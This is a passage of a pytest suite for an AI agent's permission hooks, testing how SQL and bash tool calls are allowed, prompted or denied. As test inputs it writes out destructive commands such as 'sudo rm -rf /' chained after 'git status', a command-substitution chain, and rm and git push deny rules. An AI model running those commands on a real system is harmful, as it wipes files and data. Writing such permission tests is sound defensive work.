        hooks = self._hooks(mock_broker, config, project_root=str(tmp_path))
        with pytest.raises(PermissionDeniedException):
            await hooks.on_tool_start(self._context("changing.sql"), MagicMock(), SimpleNamespace(name="export_query"))
        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_export_reuses_an_existing_sql_read_session_grant(self, mock_broker):
        config = get_profile("normal").model_copy(deep=True)
        config.sql_statements.read = PermissionLevel.ASK
        hooks = self._hooks(mock_broker, config)
        hooks.permission_manager.approve_for_session("db_tools", "execute_sql.select")
        await hooks.on_tool_start(self._context(), MagicMock(), SimpleNamespace(name="export_query"))
        mock_broker.request.assert_not_called()


class TestExecuteSqlPermission:
    """Statement-type gating for ``db_tools.execute_sql`` via _handle_sql_permission."""

    def _make_hooks(self, mock_broker, config, non_interactive=False, project_root=None):
        registry = ToolRegistry()
        tool_mock = MagicMock()
        tool_mock.name = "execute_sql"
        registry.register_tools("db_tools", [tool_mock])
        manager = PermissionManager(global_config=config)
        return PermissionHooks(
            broker=mock_broker,
            permission_manager=manager,
            node_name="chat",
            tool_registry=registry,
            non_interactive=non_interactive,
            project_root=project_root,
        )

    @staticmethod
    def _ctx(sql):
        import json

        ctx = MagicMock()
        ctx.tool_arguments = json.dumps({"sql": sql})
        return ctx

    @staticmethod
    def _tool():
        t = MagicMock()
        t.name = "execute_sql"
        return t

    @pytest.mark.asyncio
    @pytest.mark.parametrize("profile", ["normal", "auto"])
    @pytest.mark.parametrize("non_interactive", [False, True])
    async def test_malformed_arguments_defer_to_tool_recovery_without_prompt(
        self,
        mock_broker,
        profile,
        non_interactive,
    ):
        """Malformed calls reach the no-execute recovery path in every default mode."""
        hooks = self._make_hooks(
            mock_broker,
            get_profile(profile),
            non_interactive=non_interactive,
        )
        context = MagicMock()
        context.tool_arguments = '{"sql":"SELECT 1","min_rows":,"max_rows":}'

        await hooks.on_tool_start(context, MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_read_auto_allows_under_normal_default_ask(self, mock_broker):
        """A SELECT auto-allows even when the profile default is ASK — no prompt."""
        config = PermissionConfig(default_permission=PermissionLevel.ASK, rules=[])
        hooks = self._make_hooks(mock_broker, config)

        await hooks.on_tool_start(self._ctx("SELECT * FROM users"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_metadata_show_auto_allows(self, mock_broker):
        config = PermissionConfig(default_permission=PermissionLevel.ASK, rules=[])
        hooks = self._make_hooks(mock_broker, config)

        await hooks.on_tool_start(self._ctx("SHOW TABLES"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_write_prompts_and_allows_on_yes(self, mock_broker):
        """An INSERT defers to the normal ASK flow; user 'y' lets it through."""
        config = PermissionConfig(default_permission=PermissionLevel.ASK, rules=[])
        hooks = self._make_hooks(mock_broker, config)
        # InteractionBroker.request returns List[List[str]]; mirror that shape.
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("INSERT INTO users VALUES (1)"), MagicMock(), self._tool())

        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_write_rejected_on_no(self, mock_broker):
        config = PermissionConfig(default_permission=PermissionLevel.ASK, rules=[])
        hooks = self._make_hooks(mock_broker, config)
        mock_broker.request = AsyncMock(return_value=[["n"]])

        with pytest.raises(PermissionDeniedException):
            await hooks.on_tool_start(self._ctx("DELETE FROM users"), MagicMock(), self._tool())

    @pytest.mark.asyncio
    async def test_ddl_prompts(self, mock_broker):
        config = PermissionConfig(default_permission=PermissionLevel.ASK, rules=[])
        hooks = self._make_hooks(mock_broker, config)
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("CREATE TABLE t (id INT)"), MagicMock(), self._tool())

        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_unknown_or_unparseable_sql_prompts(self, mock_broker):
        """An unresolvable .sql path / unparseable text is non-read → ASK (fail safe).

        With no ``project_root`` set the ``.sql`` file cannot be read, so the gate
        keeps the path as-is, classifies it UNKNOWN, and prompts.
        """
        config = PermissionConfig(default_permission=PermissionLevel.ASK, rules=[])
        hooks = self._make_hooks(mock_broker, config)
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("sql/session_1/q.sql"), MagicMock(), self._tool())

        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_readonly_sql_file_auto_allows(self, mock_broker, tmp_path):
        """A .sql file holding a read-only SELECT is resolved and auto-allows.

        The gate reads the workspace-relative file (same logic as the tool) so a
        read-only file does not trigger an unnecessary confirmation prompt.
        """
        sql_dir = tmp_path / "sql"
        sql_dir.mkdir()
        (sql_dir / "probe.sql").write_text("SELECT * FROM users LIMIT 10")
        config = PermissionConfig(default_permission=PermissionLevel.ASK, rules=[])
        hooks = self._make_hooks(mock_broker, config, project_root=str(tmp_path))

        await hooks.on_tool_start(self._ctx("sql/probe.sql"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_write_sql_file_prompts(self, mock_broker, tmp_path):
        """A .sql file holding a write is resolved to its real type and prompts."""
        sql_dir = tmp_path / "sql"
        sql_dir.mkdir()
        (sql_dir / "load.sql").write_text("INSERT INTO users VALUES (1)")
        config = PermissionConfig(default_permission=PermissionLevel.ASK, rules=[])
        hooks = self._make_hooks(mock_broker, config, project_root=str(tmp_path))
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("sql/load.sql"), MagicMock(), self._tool())

        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_read_respects_explicit_deny(self, mock_broker):
        """An explicit DENY on execute_sql blocks even a read."""
        config = PermissionConfig(
            default_permission=PermissionLevel.ASK,
            rules=[PermissionRule(tool="db_tools", pattern="execute_sql", permission=PermissionLevel.DENY)],
        )
        hooks = self._make_hooks(mock_broker, config)

        with pytest.raises(PermissionDeniedException):
            await hooks.on_tool_start(self._ctx("SELECT 1"), MagicMock(), self._tool())

    @pytest.mark.asyncio
    async def test_write_non_interactive_raises_without_prompt(self, mock_broker):
        config = PermissionConfig(default_permission=PermissionLevel.ASK, rules=[])
        hooks = self._make_hooks(mock_broker, config, non_interactive=True)

        with pytest.raises(PermissionDeniedException):
            await hooks.on_tool_start(self._ctx("UPDATE users SET a = 1"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_write_allowed_under_dangerous_default(self, mock_broker):
        """Dangerous profile (default ALLOW) lets writes through with no prompt."""
        config = PermissionConfig(default_permission=PermissionLevel.ALLOW, rules=[])
        hooks = self._make_hooks(mock_broker, config)

        await hooks.on_tool_start(self._ctx("INSERT INTO t VALUES (1)"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_session_always_allow_is_bucketed_by_sql_type(self, mock_broker):
        """'Always allow' is keyed by the concrete SQL type, not a coarse class.

        The session approval is bucketed per type (``execute_sql.insert`` /
        ``.update`` / ``.ddl``), so approving an INSERT only auto-approves later
        INSERTs — a different type (UPDATE, DROP) still prompts.
        """
        config = PermissionConfig(default_permission=PermissionLevel.ASK, rules=[])
        hooks = self._make_hooks(mock_broker, config)
        mock_broker.request = AsyncMock(return_value=[["a"]])  # "always allow (session)"

        # First INSERT: prompts once and approves the ``insert`` bucket.
        await hooks.on_tool_start(self._ctx("INSERT INTO t VALUES (1)"), MagicMock(), self._tool())
        assert mock_broker.request.await_count == 1

        # Another INSERT (same type): served from the session cache, no prompt.
        await hooks.on_tool_start(self._ctx("INSERT INTO t VALUES (2)"), MagicMock(), self._tool())
        assert mock_broker.request.await_count == 1

        # An UPDATE (different type) is NOT covered by the insert bucket → prompts.
        await hooks.on_tool_start(self._ctx("UPDATE t SET a = 1"), MagicMock(), self._tool())
        assert mock_broker.request.await_count == 2

        # A DDL (different type again) → prompts once more.
        await hooks.on_tool_start(self._ctx("DROP TABLE t"), MagicMock(), self._tool())
        assert mock_broker.request.await_count == 3


class TestExecuteSqlClassRules:
    """Statement-class gating for ``execute_sql`` when ``sql_statements`` rules are present."""

    def _make_hooks(
        self,
        mock_broker,
        config,
        non_interactive=False,
        project_root=None,
        project_sql_allows=None,
        config_mutable=True,
    ):
        registry = ToolRegistry()
        tool_mock = MagicMock()
        tool_mock.name = "execute_sql"
        registry.register_tools("db_tools", [tool_mock])
        manager = PermissionManager(global_config=config, project_sql_allows=project_sql_allows)
        return PermissionHooks(
            broker=mock_broker,
            permission_manager=manager,
            node_name="chat",
            tool_registry=registry,
            non_interactive=non_interactive,
            project_root=project_root,
            config_mutable=config_mutable,
        )

    @staticmethod
    def _normal_config(**rule_overrides):
        return PermissionConfig(
            default_permission=PermissionLevel.ASK,
            rules=[],
            sql_statements=SqlStatementRules(**rule_overrides),
        )

    @staticmethod
    def _auto_config():
        return PermissionConfig(
            default_permission=PermissionLevel.ASK,
            rules=[],
            sql_statements=SqlStatementRules(write=PermissionLevel.ALLOW),
        )

    @staticmethod
    def _ctx(sql):
        import json

        ctx = MagicMock()
        ctx.tool_arguments = json.dumps({"sql": sql})
        return ctx

    @staticmethod
    def _tool():
        t = MagicMock()
        t.name = "execute_sql"
        return t

    @pytest.mark.asyncio
    async def test_normal_read_auto_allows(self, mock_broker):
        hooks = self._make_hooks(mock_broker, self._normal_config())

        await hooks.on_tool_start(self._ctx("SELECT * FROM users"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    @pytest.mark.parametrize(
        "sql",
        [
            "INSERT INTO t VALUES (1)",
            "CREATE TABLE t (id INT)",
            "UPDATE t SET a = 1",
            "DROP TABLE t",
        ],
    )
    async def test_normal_write_and_destructive_prompt(self, mock_broker, sql):
        hooks = self._make_hooks(mock_broker, self._normal_config())
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx(sql), MagicMock(), self._tool())

        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    @pytest.mark.parametrize(
        "sql",
        [
            "INSERT INTO t VALUES (1)",
            "CREATE TABLE t (id INT)",
            "COMMENT ON TABLE t IS 'x'",
            "USE analytics",
        ],
    )
    async def test_auto_non_destructive_writes_auto_allow(self, mock_broker, sql):
        """Under auto's ruleset (write=ALLOW), non-destructive writes never prompt."""
        hooks = self._make_hooks(mock_broker, self._auto_config())

        await hooks.on_tool_start(self._ctx(sql), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    @pytest.mark.parametrize(
        "sql",
        [
            "UPDATE t SET a = 1",
            "DELETE FROM t",
            "DROP TABLE t",
            "TRUNCATE TABLE t",
            "ALTER TABLE t ADD COLUMN b INT",
            "MERGE INTO t USING s ON t.id = s.id WHEN MATCHED THEN UPDATE SET a = 1",
        ],
    )
    async def test_auto_destructive_still_prompts(self, mock_broker, sql):
        """Destructive statements prompt under auto despite write=ALLOW."""
        hooks = self._make_hooks(mock_broker, self._auto_config())
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx(sql), MagicMock(), self._tool())

        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_auto_unknown_prompts(self, mock_broker):
        """Unparseable SQL stays ASK under auto (fail safe), despite write=ALLOW."""
        hooks = self._make_hooks(mock_broker, self._auto_config())
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("FROBNICATE THE WIDGETS"), MagicMock(), self._tool())

        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_class_deny_raises_without_prompt(self, mock_broker):
        hooks = self._make_hooks(mock_broker, self._normal_config(destructive=PermissionLevel.DENY))

        with pytest.raises(PermissionDeniedException, match="sql_statements"):
            await hooks.on_tool_start(self._ctx("DROP TABLE t"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_session_bucket_is_per_kind_not_per_class(self, mock_broker):
        """Approving DROP for the session must not cover TRUNCATE (same class)."""
        hooks = self._make_hooks(mock_broker, self._auto_config())
        mock_broker.request = AsyncMock(return_value=[["a"]])

        await hooks.on_tool_start(self._ctx("DROP TABLE t"), MagicMock(), self._tool())
        assert mock_broker.request.await_count == 1

        # Same kind: served from the session cache.
        await hooks.on_tool_start(self._ctx("DROP TABLE u"), MagicMock(), self._tool())
        assert mock_broker.request.await_count == 1

        # Different kind in the same (destructive) class: prompts again.
        await hooks.on_tool_start(self._ctx("TRUNCATE TABLE t"), MagicMock(), self._tool())
        assert mock_broker.request.await_count == 2

    @pytest.mark.asyncio
    async def test_project_grant_bypasses_prompt(self, mock_broker):
        hooks = self._make_hooks(mock_broker, self._auto_config(), project_sql_allows=["drop"])

        await hooks.on_tool_start(self._ctx("DROP TABLE t"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_project_grant_is_exact_kind(self, mock_broker):
        """A ``drop`` grant must not cover TRUNCATE (or any other kind)."""
        hooks = self._make_hooks(mock_broker, self._auto_config(), project_sql_allows=["drop"])
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("TRUNCATE TABLE t"), MagicMock(), self._tool())

        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_project_choice_persists_and_covers_session(self, mock_broker, tmp_path):
        hooks = self._make_hooks(mock_broker, self._auto_config(), project_root=str(tmp_path))
        mock_broker.request = AsyncMock(return_value=[["p"]])

        await hooks.on_tool_start(self._ctx("DELETE FROM t"), MagicMock(), self._tool())

        config_file = tmp_path / ".datus" / "config.yml"
        assert config_file.exists()
        import yaml

        assert yaml.safe_load(config_file.read_text())["sql_allow"] == ["delete"]

        # Later same-kind calls this session skip the prompt.
        await hooks.on_tool_start(self._ctx("DELETE FROM u"), MagicMock(), self._tool())
        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_project_choice_not_offered_for_unknown(self, mock_broker):
        """The prompt for unparseable SQL must not include the project choice."""
        hooks = self._make_hooks(mock_broker, self._auto_config())
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("FROBNICATE THE WIDGETS"), MagicMock(), self._tool())

        event = mock_broker.request.await_args.args[0][0]
        assert "p" not in event.choices
        assert set(event.choices) == {"y", "a", "n"}

    @pytest.mark.asyncio
    async def test_project_choice_offered_for_destructive(self, mock_broker):
        """Destructive kinds DO offer the project choice (user decision)."""
        hooks = self._make_hooks(mock_broker, self._auto_config())
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("DROP TABLE t"), MagicMock(), self._tool())

        event = mock_broker.request.await_args.args[0][0]
        assert event.choices["p"] == "Allow 'drop' (project)"

    @pytest.mark.asyncio
    async def test_project_choice_not_offered_when_config_is_immutable(self, mock_broker):
        hooks = self._make_hooks(mock_broker, self._auto_config(), config_mutable=False)
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("DROP TABLE t"), MagicMock(), self._tool())

        event = mock_broker.request.await_args.args[0][0]
        assert set(event.choices) == {"y", "a", "n"}

    @pytest.mark.asyncio
    async def test_rejection_raises(self, mock_broker):
        hooks = self._make_hooks(mock_broker, self._auto_config())
        mock_broker.request = AsyncMock(return_value=[["n"]])

        with pytest.raises(PermissionDeniedException, match="User rejected"):
            await hooks.on_tool_start(self._ctx("DROP TABLE t"), MagicMock(), self._tool())

    @pytest.mark.asyncio
    async def test_non_interactive_destructive_raises_without_prompt(self, mock_broker):
        hooks = self._make_hooks(mock_broker, self._auto_config(), non_interactive=True)

        with pytest.raises(PermissionDeniedException):
            await hooks.on_tool_start(self._ctx("DELETE FROM t"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_non_interactive_auto_write_allowed(self, mock_broker):
        """Workflow flows under auto rules run non-destructive writes silently."""
        hooks = self._make_hooks(mock_broker, self._auto_config(), non_interactive=True)

        await hooks.on_tool_start(self._ctx("INSERT INTO t VALUES (1)"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_sql_file_with_drop_prompts_as_destructive(self, mock_broker, tmp_path):
        """A .sql file is resolved so a DROP inside prompts even under auto."""
        sql_dir = tmp_path / "sql"
        sql_dir.mkdir()
        (sql_dir / "cleanup.sql").write_text("DROP TABLE staging")
        hooks = self._make_hooks(mock_broker, self._auto_config(), project_root=str(tmp_path))
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("sql/cleanup.sql"), MagicMock(), self._tool())

        assert mock_broker.request.await_count == 1
        event = mock_broker.request.await_args.args[0][0]
        assert "drop" in event.content

    @pytest.mark.asyncio
    async def test_explicit_allow_rule_bypasses_class_rules(self, mock_broker):
        """A user ``db_tools/execute_sql: allow`` rule remains the escape hatch."""
        config = PermissionConfig(
            default_permission=PermissionLevel.ASK,
            rules=[PermissionRule(tool="db_tools", pattern="execute_sql", permission=PermissionLevel.ALLOW)],
            sql_statements=SqlStatementRules(destructive=PermissionLevel.DENY),
        )
        hooks = self._make_hooks(mock_broker, config)

        await hooks.on_tool_start(self._ctx("DROP TABLE t"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_explicit_deny_rule_beats_class_allow(self, mock_broker):
        """A coarse DENY rule blocks even reads regardless of class rules."""
        config = PermissionConfig(
            default_permission=PermissionLevel.ASK,
            rules=[PermissionRule(tool="db_tools", pattern="execute_sql", permission=PermissionLevel.DENY)],
            sql_statements=SqlStatementRules(),
        )
        hooks = self._make_hooks(mock_broker, config)

        with pytest.raises(PermissionDeniedException):
            await hooks.on_tool_start(self._ctx("SELECT 1"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_replace_prompts_as_destructive_under_auto(self, mock_broker):
        """REPLACE INTO deletes matched rows first — it must not ride write=ALLOW."""
        hooks = self._make_hooks(mock_broker, self._auto_config())
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("REPLACE INTO t VALUES (1)"), MagicMock(), self._tool())

        assert mock_broker.request.await_count == 1


class TestFormatToolArgsMarkdown:
    """Unit tests for the ``_format_tool_args_markdown`` rendering helper.

    Replaces the old single-line ``json.dumps`` + 200-char truncation: scalars
    render inline, the ``sql`` arg / long strings move into fenced code blocks,
    and nested structures render as pretty JSON — never truncated.
    """

    @staticmethod
    def _fmt(args):
        return permission_hooks_module._format_tool_args_markdown(args)

    def test_empty_args_returns_empty_string(self):
        """Empty args produce no markdown so callers can skip the section."""
        assert self._fmt({}) == ""

    def test_scalars_render_inline(self):
        """Short scalars render inline as ``**key:** `value``` with no code fence."""
        out = self._fmt({"database": "sales", "limit": 10, "dry_run": True, "note": None})
        assert "**database:** `sales`" in out
        assert "**limit:** `10`" in out
        assert "**dry_run:** `True`" in out
        assert "**note:** `None`" in out
        assert "```" not in out
        # Section header is present.
        assert "**Arguments**" in out

    def test_sql_arg_uses_sql_fence_and_is_not_truncated(self):
        """The ``sql`` argument lands in a ```sql block with its full text."""
        long_sql = "INSERT INTO orders (id, amount) VALUES " + ", ".join(f"({i}, {i * 1.5})" for i in range(50))
        assert len(long_sql) > 200  # would have been truncated by the old code
        out = self._fmt({"sql": long_sql})
        assert "```sql" in out
        assert long_sql in out  # full statement preserved
        assert "..." not in out  # no truncation marker

    def test_long_non_sql_string_uses_plain_fence(self):
        """A long/multi-line non-sql string goes into a language-less fence."""
        text = "line one\nline two\nline three"
        out = self._fmt({"body": text})
        assert "**body:**" in out
        assert "```\n" in out  # language-less fence opener
        assert "```sql" not in out
        assert text in out

    def test_nested_value_renders_pretty_json(self):
        """dict/list values render as multi-line pretty JSON in a ```json block."""
        nested = {"filters": {"region": {"in": ["us", "eu"]}}, "cols": ["a", "b"]}
        out = self._fmt(nested)
        assert "```json" in out
        # Pretty-printed (indented, multi-line), not a single compact line.
        assert "\n  " in out
        # Deeply nested content is preserved.
        assert '"region"' in out
        assert '"in"' in out

    def test_short_string_at_threshold_stays_inline(self):
        """A string at the inline boundary is not forced into a code fence."""
        value = "x" * permission_hooks_module._INLINE_ARG_MAX
        out = self._fmt({"k": value})
        assert f"**k:** `{value}`" in out
        assert "```" not in out


class TestPermissionPromptContent:
    """End-to-end check that ``_request_user_confirmation`` builds rich content."""

    def _make_hooks(self, mock_broker):
        manager = PermissionManager(global_config=PermissionConfig())
        return PermissionHooks(
            broker=mock_broker,
            permission_manager=manager,
            node_name="chat",
            tool_registry=ToolRegistry(),
        )

    @staticmethod
    def _ctx(args):
        import json

        ctx = MagicMock()
        ctx.tool_arguments = json.dumps(args)
        return ctx

    @pytest.mark.asyncio
    async def test_content_includes_sql_block_without_truncation(self, mock_broker):
        """The InteractionEvent content carries a full, highlighted SQL block."""
        mock_broker.request = AsyncMock(return_value=[["y"]])
        hooks = self._make_hooks(mock_broker)
        long_sql = "INSERT INTO orders VALUES " + ", ".join(f"({i})" for i in range(60))

        approved = await hooks._request_user_confirmation(
            "db_tools", "execute_sql.insert", self._ctx({"sql": long_sql})
        )

        assert approved is True
        event = mock_broker.request.call_args.args[0][0]
        assert "```sql" in event.content
        assert long_sql in event.content  # not truncated
        assert "..." not in event.content

    @pytest.mark.asyncio
    async def test_content_has_no_arguments_section_when_args_empty(self, mock_broker):
        """With no args, the content omits the Arguments section entirely."""
        mock_broker.request = AsyncMock(return_value=[["n"]])
        hooks = self._make_hooks(mock_broker)

        approved = await hooks._request_user_confirmation("skills", "deep-analysis", self._ctx({}))

        assert approved is False
        event = mock_broker.request.call_args.args[0][0]
        assert "**Arguments**" not in event.content
        assert "Permission Request" in event.content


class BashHooksMixin:
    """Shared ``bash_tools.bash`` gate fixtures for the bash permission suites.

    One copy of the builders instead of one per test class, so a
    ``PermissionHooks`` constructor change lands in a single place. Every
    keyword defaults to the value the classes were passing implicitly, so
    inheriting is behaviour-preserving.
    """

    def _make_hooks(
        self,
        mock_broker,
        bash_commands=None,
        rules=None,
        non_interactive=False,
        project_root=None,
        config_mutable=True,
        bash_classifier=None,
        default=PermissionLevel.ASK,
    ):
        from datus.tools.permission.bash_rules import BashCommandRules

        registry = ToolRegistry()
        tool_mock = MagicMock()
        tool_mock.name = "bash"
        registry.register_tools("bash_tools", [tool_mock])
        config = PermissionConfig(
            default_permission=default,
            rules=rules
            if rules is not None
            else [PermissionRule(tool="bash_tools", pattern="bash", permission=PermissionLevel.ASK)],
            bash_commands=BashCommandRules(**bash_commands) if isinstance(bash_commands, dict) else bash_commands,
        )
        manager = PermissionManager(global_config=config)
        hooks = PermissionHooks(
            broker=mock_broker,
            permission_manager=manager,
            node_name="chat",
            tool_registry=registry,
            non_interactive=non_interactive,
            project_root=project_root,
            config_mutable=config_mutable,
            bash_classifier=bash_classifier,
        )
        return hooks, manager

    @staticmethod
    def _ctx(command):
        import json

        ctx = MagicMock()
        ctx.tool_arguments = json.dumps({"command": command})
        return ctx

    @staticmethod
    def _tool():
        t = MagicMock()
        t.name = "bash"
        return t


class TestBashCommandPermission(BashHooksMixin):
    """Command-level gating for ``bash_tools.bash`` via _handle_bash_permission."""

    @pytest.mark.asyncio
    async def test_unanswered_bash_approval_expires_and_retires_the_prompt(self):
        broker = InteractionBroker()
        hooks, manager = self._make_hooks(
            broker, bash_commands={"ask": ["git log:*"], "confirmation_timeout_seconds": 0.01}
        )
        actions = broker.fetch()
        task = asyncio.create_task(hooks.on_tool_start(self._ctx("git log -1"), MagicMock(), self._tool()))
        prompt = await asyncio.wait_for(anext(actions), 1)
        with pytest.raises(PermissionDeniedException, match="confirmation timed out"):
            await asyncio.wait_for(task, 1)

        notice = await asyncio.wait_for(anext(actions), 1)
        notice_event = action_to_sse_event(notice, 1, "notice")
        assert notice_event.data.payload.content[0].payload["timedOutInteractionKey"] == prompt.action_id
        assert not await broker.submit(prompt.action_id, [["y"]])
        assert not manager._session_approvals
        await actions.aclose()

    @pytest.mark.asyncio
    async def test_allow_rule_bypasses_prompt(self, mock_broker):
        hooks, _ = self._make_hooks(mock_broker, bash_commands={"allow": ["git log:*"]})

        await hooks.on_tool_start(self._ctx("git log --oneline -5"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    @pytest.mark.parametrize("invalid_timeout", [0, -1, "invalid"])
    async def test_invalid_bash_timeout_preserves_deny_rule(self, mock_broker, invalid_timeout):
        config = AgentConfig.__new__(AgentConfig)
        config.plugins_enabled = False
        permissions = config._init_permissions_config(
            {
                "profile": "dangerous",
                "bash_commands": {"deny": ["git status"], "confirmation_timeout_seconds": invalid_timeout},
            }
        )
        registry = ToolRegistry({"bash": "bash_tools"})
        hooks = PermissionHooks(
            broker=mock_broker,
            permission_manager=PermissionManager(global_config=permissions),
            node_name="chat",
            tool_registry=registry,
        )

        with pytest.raises(PermissionDeniedException, match="git status"):
            await hooks.on_tool_start(self._ctx("git status"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_deny_rule_raises_naming_pattern(self, mock_broker):
        hooks, _ = self._make_hooks(mock_broker, bash_commands={"allow": ["git:*"], "deny": ["git push:*"]})

        with pytest.raises(PermissionDeniedException, match="git push"):
            await hooks.on_tool_start(self._ctx("git push origin main"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_unanchored_deny_catches_wrapped_command(self, mock_broker):
        hooks, _ = self._make_hooks(mock_broker, bash_commands={"deny": ["rm:*"]})

        with pytest.raises(PermissionDeniedException):
            await hooks.on_tool_start(self._ctx("xargs rm -rf build"), MagicMock(), self._tool())

    @pytest.mark.asyncio
    async def test_missing_ruleset_falls_back_to_coarse_ask(self, mock_broker):
        """No bash_commands → legacy behavior: the coarse ASK rule prompts."""
        hooks, _ = self._make_hooks(mock_broker, bash_commands=None)
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx("git log"), MagicMock(), self._tool())

        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    async def test_explicit_category_deny_defers_to_main_flow(self, mock_broker):
        """A coarse bash_tools.bash DENY rule wins over command-level allows."""
        hooks, _ = self._make_hooks(
            mock_broker,
            bash_commands={"allow": ["git log:*"]},
            rules=[PermissionRule(tool="bash_tools", pattern="bash", permission=PermissionLevel.DENY)],
        )

        with pytest.raises(PermissionDeniedException, match="blocked by"):
            await hooks.on_tool_start(self._ctx("git log"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_non_interactive_ask_raises_without_prompt(self, mock_broker):
        hooks, _ = self._make_hooks(mock_broker, bash_commands={"allow": ["git log:*"]}, non_interactive=True)

        with pytest.raises(PermissionDeniedException, match="non-interactively"):
            await hooks.on_tool_start(self._ctx("cargo build"), MagicMock(), self._tool())

        mock_broker.request.assert_not_called()

    @pytest.mark.asyncio
    async def test_ask_prompts_and_deny_choice_raises(self, mock_broker):
        hooks, _ = self._make_hooks(mock_broker, bash_commands={"allow": ["git log:*"]})
        mock_broker.request = AsyncMock(return_value=[["n"]])

        with pytest.raises(PermissionDeniedException, match="rejected"):
            await hooks.on_tool_start(self._ctx("cargo build"), MagicMock(), self._tool())

    @pytest.mark.asyncio
    async def test_session_allow_buckets_by_prefix(self, mock_broker):
        """'a' approves the bucket; same bucket skips, different bucket prompts."""
        hooks, manager = self._make_hooks(mock_broker, bash_commands={"allow": ["git log:*"]})
        mock_broker.request = AsyncMock(return_value=[["a"]])

        await hooks.on_tool_start(self._ctx("git push origin main"), MagicMock(), self._tool())
        assert manager._session_approvals.get("bash_tools.bash::git push") is True

        # same bucket: no second prompt
        await hooks.on_tool_start(self._ctx("git push origin dev"), MagicMock(), self._tool())
        assert mock_broker.request.await_count == 1

        # different bucket prompts again
        await hooks.on_tool_start(self._ctx("git rebase main"), MagicMock(), self._tool())
        assert mock_broker.request.await_count == 2

    @pytest.mark.asyncio
    async def test_project_allow_persists_and_applies(self, mock_broker, tmp_path):
        """'p' writes .datus/config.yml, updates live config, caches session bucket."""
        from datus.configuration.project_config import load_project_override

        hooks, manager = self._make_hooks(
            mock_broker, bash_commands={"allow": ["git log:*"]}, project_root=str(tmp_path)
        )
        mock_broker.request = AsyncMock(return_value=[["p"]])

        await hooks.on_tool_start(self._ctx("make test"), MagicMock(), self._tool())

        override = load_project_override(str(tmp_path))
        assert override.bash_allow == ["make test:*"]
        assert "make test:*" in manager.global_config.bash_commands.allow
        # later same-prefix command auto-allows via the live rule (no prompt)
        await hooks.on_tool_start(self._ctx("make test -j4"), MagicMock(), self._tool())
        assert mock_broker.request.await_count == 1

    @pytest.mark.asyncio
    @pytest.mark.parametrize(
        "command",
        [
            "git status && sudo rm -rf /",  # wrapper sub-command
            "git status && echo $(id)",  # command substitution
            "git status & rm -rf /",  # background: not segmentable
        ],
    )
    async def test_safety_forced_prompt_offers_no_project_choice(self, mock_broker, command):
        """One safety-ceiling sub-command withholds 'p' from the whole chain."""
        hooks, _ = self._make_hooks(mock_broker, bash_commands={"allow": ["git status"]})
        mock_broker.request = AsyncMock(return_value=[["y"]])

        await hooks.on_tool_start(self._ctx(command), MagicMock(), self._tool())

        event = mock_broker.request.await_args.args[0][0]
        assert "p" not in event.choices
        assert "y" in event.choices and "a" in event.choices and "n" in event.choices

    @pytest.mark.asyncio
    async def test_ask_rule_hit_offers_no_project_choice(self, mock_broker):
        """Explicit ask rules mean 'review every time' — no 'p' offered."""
        hooks, _ = self._make_hooks(mock_broker, bash_commands={"ask": ["docker:*"]})
